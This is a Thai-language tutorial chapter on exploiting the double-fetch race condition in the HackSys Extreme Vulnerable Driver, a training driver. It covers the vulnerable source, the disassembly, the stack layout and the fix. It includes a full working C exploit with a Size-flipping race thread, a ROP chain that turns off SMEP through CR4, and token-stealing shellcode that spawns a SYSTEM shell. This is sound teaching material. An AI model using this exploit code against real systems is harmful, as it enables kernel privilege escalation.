---
title: "HEVD: Double Fetch"
order: 20
draft: true
description: Driver เช็คขนาดแล้ว แต่อ่านค่าเดิมซ้ำอีกรอบ เราเลยแอบเปลี่ยนมันระหว่างทาง
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-double-fetch/cover.png
downloads:
  - name: win-hevd-double-fetch.zip
    url: /downloads/pwnbook/windows/win-hevd-double-fetch.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ในบท [Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) `Driver` ไม่ได้เช็คขนาดเลย บทนี้ `Driver` **เช็คแล้ว** ครับ เช็คถูกด้วย แต่ก็ยัง overflow ได้อยู่ดี

บัคตัวนี้ไม่มีในฝั่ง User ที่เราเรียนมา เพราะมันเกิดจากธรรมชาติของ `Kernel` เองที่ต้อง **อ่านข้อมูลจาก memory ของ User** ซึ่งเป็น memory ที่ `Kernel` ไม่ได้เป็นเจ้าของ และ เจ้าของตัวจริง (เรา) จะแก้มันตอนไหนก็ได้ แม้แต่ตอนที่ `Kernel` กำลังอ่านอยู่

ชื่อของมันคือ **`Double Fetch`** หรือที่บางคนเรียกว่า `TOCTOU` (Time Of Check to Time Of Use)

> [!NOTE]
> Lab ใช้ตัวเดิมได้เลยครับ และ บทนี้ต้องใช้เครื่องที่มี **CPU 2 core ขึ้นไป**

----
# ช่องโหว่

source อยู่ในไฟล์ [DoubleFetch.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/DoubleFetch.c)

```c title="DoubleFetch.c (ตัดมาบางส่วน)" {3,4,11,18,24}
typedef struct _DOUBLE_FETCH
{
    PVOID Buffer;
    SIZE_T Size;
} DOUBLE_FETCH, *PDOUBLE_FETCH;

__declspec(safebuffers)
NTSTATUS
TriggerDoubleFetch(_In_ PDOUBLE_FETCH UserDoubleFetch)
{
    ULONG KernelBuffer[BUFFER_SIZE] = { 0 };                        // 0x800 bytes

    __try
    {
        UserBuffer = UserDoubleFetch->Buffer;
        ProbeForRead(UserBuffer, sizeof(KernelBuffer), (ULONG)__alignof(UCHAR));

        if (UserDoubleFetch->Size > sizeof(KernelBuffer))           // [1] อ่านครั้งที่ 1 (เช็ค)
        {
            Status = STATUS_INVALID_PARAMETER;
            return Status;
        }

        RtlCopyMemory((PVOID)KernelBuffer, UserBuffer, UserDoubleFetch->Size);   // [2] อ่านครั้งที่ 2 (ใช้)
    }
    ...
}
```

ดูเผิน ๆ ไม่มีอะไรผิดเลยครับ `[1]` เช็คว่า `Size` ไม่เกินขนาด buffer แล้ว `[2]` ค่อย copy

ปัญหาคือ `UserDoubleFetch` เป็น pointer ไปที่ **struct ที่อยู่ใน memory ของเรา** และ `Driver` ไปอ่าน `->Size` จากตรงนั้น **2 รอบ** ซึ่งเห็นชัดมากใน assembly

```text title="WinDbg"
HEVD!TriggerDoubleFetch:
...
4c8b4f08        mov     r9,qword ptr [rdi+8]        ; [1] อ่าน Size จาก memory ของ User
4d3bcf          cmp     r9,r15                      ;     เทียบกับ 0x800
7614            jbe     HEVD!TriggerDoubleFetch+0xdc
...
HEVD!TriggerDoubleFetch+0xdc:
4c8b4708        mov     r8,qword ptr [rdi+8]        ; [2] อ่าน Size อีกรอบ จากที่เดิม
488b17          mov     rdx,qword ptr [rdi]
488d4c2420      lea     rcx,[rsp+20h]
e8aaa8f7ff      call    HEVD!memcpy
```

เพราะฉะนั้นแล้วถ้าเราเปลี่ยน `Size` **หลัง `[1]` แต่ก่อน `[2]`** ได้ การเช็คก็ไม่มีความหมายอีกต่อไป

```flow title="Race ที่เราต้องชนะ"
+ Thread 2 | Size = 0x10 |
Thread 1 (Kernel) | [1] อ่าน Size = 0x10 | `0x10 <= 0x800` ผ่าน
! Thread 2 | Size = 0x828 | ← ต้องเกิดตรงนี้พอดี
! Thread 1 (Kernel) | [2] อ่าน Size = 0x828 | `memcpy` 0x828 bytes ลง buffer 0x800
```

> [!IMPORTANT]
> บัคประเภทนี้เรียกรวม ๆ ว่า `Race Condition` ครับ ผลลัพธ์ขึ้นอยู่กับว่าใครทำอะไรก่อนหลัง ซึ่งเราคุมตรง ๆ ไม่ได้ ทำได้แค่ **ลองซ้ำไปเรื่อย ๆ** จนกว่าจังหวะจะตรง

| | ค่า |
|:---|:---|
| `IOCTL` code | `0x222037` |

# Stack Layout

พอชนะ race ได้ มันก็คือ `Stack Buffer Overflow` ธรรมดาแล้วครับ แต่ function นี้ไม่ใช่ตัวเดียวกับบทก่อน เพราะฉะนั้นแล้ว layout ก็ไม่เหมือนกัน ต้องดูใหม่

```text title="WinDbg (ต้น และ ท้าย function)"
HEVD!TriggerDoubleFetch:
488bc4          mov     rax,rsp
48895808        mov     qword ptr [rax+8],rbx
48897010        mov     qword ptr [rax+10h],rsi
48897818        mov     qword ptr [rax+18h],rdi
4c897020        mov     qword ptr [rax+20h],r14
4157            push    r15
4881ec20080000  sub     rsp,820h
...
4c8d9c2420080000 lea     r11,[rsp+820h]
498b5b10        mov     rbx,qword ptr [r11+10h]
498b7318        mov     rsi,qword ptr [r11+18h]
498b7b20        mov     rdi,qword ptr [r11+20h]
4d8b7328        mov     r14,qword ptr [r11+28h]
498be3          mov     rsp,r11
415f            pop     r15
c3              ret
```

```stack tab="TriggerDoubleFetch" title="Stack ของ TriggerDoubleFetch"
buffer + 0x800 | saved r15
! buffer + 0x808 | Return Address
buffer + 0x810 | saved rbx
buffer + 0x818 | saved rsi
buffer + 0x820 | saved rdi
+ buffer + 0x828 | saved r14 | เราไม่ได้เขียนถึง
```
```stack tab="TriggerBufferOverflowStack" title="Stack ของ TriggerBufferOverflowStack (บทที่แล้ว)"
buffer + 0x800 | saved r15
buffer + 0x808 | saved r14
buffer + 0x810 | saved r12
! buffer + 0x818 | Return Address
buffer + 0x820 | saved rbx
buffer + 0x828 | saved rsi
```

- offset ไปถึง `Return Address` = **`0x808`**
- register ที่โดนเราทำพังมีแค่ `r15` (โดน `pop`), `rbx`, `rsi`, `rdi` (อยู่ใต้ `ROP` chain) ส่วน `r14` อยู่ถัดจาก chain 4 ช่องของเราพอดี เลยรอด และ `r12` function นี้ไม่ได้แตะเลย
- `DoubleFetchIoctlHandler` ที่อยู่เหนือขึ้นไปหน้าตาเหมือน `BufferOverflowStackIoctlHandler` ทุกอย่าง (`sub rsp, 28h`) เพราะฉะนั้นแล้ว `add rsp, 0x10` ตอนกลับก็ใช้ได้เหมือนเดิม

สรุปคือ shellcode ใช้ตัวเดิมได้เลยครับ แค่ **เอา `xor r12, r12` ออก** (เพราะรอบนี้ `r12` ยังเป็นค่าที่ถูกอยู่)

> [!TIP]
> นี่คือตัวอย่างของสิ่งที่ผมบอกไว้ในบทก่อนครับ ส่วน "กลับบ้าน" ของ shellcode ต้องดูใหม่ทุกครั้งที่ function เปลี่ยน ถึงจะเป็น `Driver` ตัวเดียวกันก็ตาม

# ชนะ Race

เราต้องการ 2 thread ที่ทำงาน **พร้อมกันจริง ๆ** บนคนละ CPU ครับ

| Thread | ทำอะไร | รันบน |
|:---|:---|:---|
| หลัก | เรียก `DeviceIoControl` วนไปเรื่อย ๆ | CPU 0 |
| `flipper` | สลับ `Size` ระหว่าง `0x10` กับ `0x828` ไม่หยุด | CPU 1 |

ในแต่ละรอบที่เรียก `IOCTL` จะเกิดได้ 3 แบบ

| ตอน `[1]` | ตอน `[2]` | ผล |
|:---|:---|:---|
| `0x828` | อะไรก็ได้ | ไม่ผ่านเช็ค `Driver` return error ไม่มีอะไรเกิดขึ้น |
| `0x10` | `0x10` | copy 16 bytes ไม่มีอะไรเกิดขึ้น |
| `0x10` | `0x828` | **overflow** 🎉 |

ข้อดีมาก ๆ ของ race ตัวนี้คือ **แพ้แล้วไม่เป็นอะไร** ครับ ไม่จอฟ้า ไม่มีอะไรพัง เราเลยลองได้ไม่จำกัดจนกว่าจะชนะ (race ในโลกจริงหลายตัวไม่ใจดีแบบนี้ แพ้ทีเดียวจอฟ้าเลยก็มี)

แล้วเราจะรู้ได้ยังไงว่าชนะแล้ว ? ก็เช็คเลยครับว่า `Token` ของเรากลายเป็น `SYSTEM` หรือยัง (`is_system()`)

# Exploit

```c title="exploit.c" {44-52,97-103}
// exploit.c : HEVD Double Fetch (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_DOUBLE_FETCH 0x222037

#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8

typedef struct {
    void  *Buffer;
    SIZE_T Size;
} DOUBLE_FETCH;

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x4d, 0x31, 0xff,                                       // xor r15, r15             ; --- เก็บกวาด ---
    0xbb, 0x03, 0x00, 0x00, 0x00,                           // mov ebx, 3
    0xbf, 0x4d, 0x00, 0x00, 0x00,                           // mov edi, 0x4d
    0x31, 0xc0,                                             // xor eax, eax             ; STATUS_SUCCESS
    0x48, 0x83, 0xc4, 0x10,                                 // add rsp, 0x10
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

DOUBLE_FETCH  req;
volatile LONG done = 0;

// [1] thread ที่ 2: สลับ Size ไปมาไม่หยุด
DWORD WINAPI flipper(LPVOID arg) {
    SetThreadAffinityMask(GetCurrentThread(), 2);           // CPU 1
    while (!done) {
        req.Size = 0x10;                                    // ผ่านเช็ค
        req.Size = 0x808 + 0x20;                            // overflow
    }
    return 0;
}

int is_system(void) {
    HANDLE token;
    char   info[256];
    DWORD  len;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    GetTokenInformation(token, TokenUser, info, sizeof(info), &len);
    CloseHandle(token);
    return IsWellKnownSid(((TOKEN_USER *)info)->User.Sid, WinLocalSystemSid);
}

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed, ret;
    static char buf[0x808 + 0x20];
    unsigned long long *rop = (unsigned long long *)(buf + 0x808);

    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    unsigned long long nt = (unsigned long long)drivers[0];
    printf("[+] nt base   = %llx\n", nt);

    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(unsigned long long *)(shellcode + 0x50) = CR4_ORIGINAL;
    *(unsigned long long *)(shellcode + 0x5a) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    // payload เหมือนบท Stack Buffer Overflow แค่ offset เปลี่ยนเป็น 0x808
    memset(buf, 'A', 0x808);
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (unsigned long long)sc;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    req.Buffer = buf;
    req.Size   = 0x10;

    SetThreadAffinityMask(GetCurrentThread(), 1);           // CPU 0
    CreateThread(NULL, 0, flipper, NULL, 0, NULL);

    // [2] thread หลัก: เรียก IOCTL ไปเรื่อย ๆ จนกว่าจะชนะ race
    int tries = 0;
    while (!is_system()) {
        DeviceIoControl(h, IOCTL_DOUBLE_FETCH, &req, sizeof(req), NULL, 0, &ret, NULL);
        tries++;
    }
    done = 1;

    printf("[+] won the race after %d tries\n", tries);
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

![system](/images/pwnbook/windows/kernel-stack-based/hevd-double-fetch/df-system.png "รอบนี้ชนะใน 20 ครั้ง")

`nt authority\system` ครับ ^^

จำนวนครั้งที่ต้องลองไม่เท่ากันทุกรอบนะครับ ผมรันไป 8 รอบ ชนะทุกรอบ เร็วสุดคือ 20 ครั้ง ช้าสุดประมาณ 2,000 ครั้ง ซึ่งก็ยังไม่ถึงวินาทีอยู่ดี

> 🤔 "ทำไมชนะง่ายจัง ?"

เพราะระหว่าง `[1]` กับ `[2]` ใน `HEVD` มี `DbgPrint` คั่นอยู่ครับ ซึ่งเป็น function ที่ใช้เวลานานพอสมควร ช่องว่างให้เราแทรกเลยกว้างมาก ในของจริงช่องว่างอาจเหลือแค่ไม่กี่ instruction ต้องลองเป็นล้านรอบ หรือ ต้องหาวิธีถ่วงเวลา `Kernel` ให้ช้าลง

# วิธีแก้

อ่านค่าจาก User **ครั้งเดียว** เก็บไว้ในตัวแปรของ `Kernel` แล้วใช้ตัวแปรนั้นตลอด version ที่ปลอดภัยใน source ของ `HEVD` ทำแบบนี้ครับ

```c
UserBuffer = UserDoubleFetch->Buffer;
UserBufferSize = UserDoubleFetch->Size;             // อ่านครั้งเดียว

if (UserBufferSize > sizeof(KernelBuffer)) { ... }

RtlCopyMemory((PVOID)KernelBuffer, UserBuffer, UserBufferSize);
```

> [!NOTE]
> บัคนี้หาด้วยการอ่าน C ยากกว่าที่คิดครับ เพราะบางที source เขียนอ่านครั้งเดียว แต่ compiler ดัน optimize ออกมาเป็นอ่าน 2 รอบเอง เวลา audit `Driver` เลยต้องดู assembly ประกอบด้วยเสมอว่ามี `mov` จาก memory ของ User ที่ address เดิมซ้ำกันหรือเปล่า

ไฟล์ทั้งหมดอยู่ใน `win-hevd-double-fetch.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
